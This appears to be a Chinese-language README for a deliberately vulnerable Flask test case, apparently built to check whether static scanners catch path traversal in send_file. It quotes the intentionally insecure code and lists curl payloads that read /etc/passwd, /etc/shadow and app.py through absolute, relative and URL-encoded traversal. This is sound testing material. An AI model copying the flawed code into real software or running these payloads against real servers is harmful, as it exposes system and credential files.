# Path Traversal Test Case 03 - send_file Basic (Length Check Only)

## 漏洞描述
本测试用例展示了使用 `flask.send_file()` 的路径穿越漏洞。应用程序将用户提供的路径与基础目录拼接后直接传递给 `send_file()`，仅做长度检查，没有路径规范化验证。

## 架构
- **入口点**: `app.py` - Flask API端点
- **控制器**: `routes/download.py` - 处理下载请求
- **服务层**: `services/download.py` - 提供文件服务 **(SINK点)**
- **模型层**: `models/download_log.py` - 访问日志
- **工具类**: `utils/path_helper.py` - 路径工具（仅长度检查）

## 数据流
```
HTTP Request (file_path parameter)
    ↓
app.py:get_file() [SOURCE]
    ↓
DownloadController.download_file() [PROPAGATION - 仅长度检查]
    ↓
DownloadService.serve_file() [SINK - PATH TRAVERSAL]
    ↓
flask.send_file(os.path.join(BASE_DIR, file_path)) [FILE ACCESS]
```

## 漏洞点

### send_file 路径穿越 (`services/download.py:20-29`)

**端点**: `GET /api/downloads/get?file_path=`

**漏洞代码**:
```python
BASE_DIR = '/var/www/downloads'

# VULNERABILITY: os.path.join does not prevent traversal
full_path = os.path.join(BASE_DIR, file_path)

# VULNERABILITY: send_file with user-controlled path
return send_file(full_path)
```

**问题**:
- `os.path.join(base, user_input)` 当 `user_input` 以 `/` 开头时，忽略 `base`
- 包含 `../` 的路径可以逃出基础目录
- 仅有长度检查，无路径规范化或 base 目录校验

## 攻击示例

```bash
# 绝对路径绕过 base_dir
curl "http://localhost:5010/api/downloads/get?file_path=/etc/passwd"

# 相对路径穿越
curl "http://localhost:5010/api/downloads/get?file_path=../../etc/passwd"

# 多层穿越
curl "http://localhost:5010/api/downloads/get?file_path=../../../etc/shadow"

# 读取应用配置
curl "http://localhost:5010/api/downloads/get?file_path=../../app.py"

# URL编码穿越
curl "http://localhost:5010/api/downloads/get?file_path=..%2F..%2Fetc%2Fpasswd"
```

## 测试方法
```bash
# 测试1: 正常下载
curl "http://localhost:5010/api/downloads/get?file_path=sample.pdf"

# 测试2: 绝对路径绕过
curl "http://localhost:5010/api/downloads/get?file_path=/etc/passwd"

# 测试3: 相对路径穿越
curl "http://localhost:5010/api/downloads/get?file_path=../../etc/passwd"
```

## 预期检测
静态扫描工具应该检测到:
- `flask.send_file()` 使用用户控制的路径
- `os.path.join()` 与用户输入组合后未做 base 目录校验
- 缺少 `os.path.realpath()` 或 `os.path.abspath()` 后的路径验证
- 没有检查最终路径是否在允许目录内
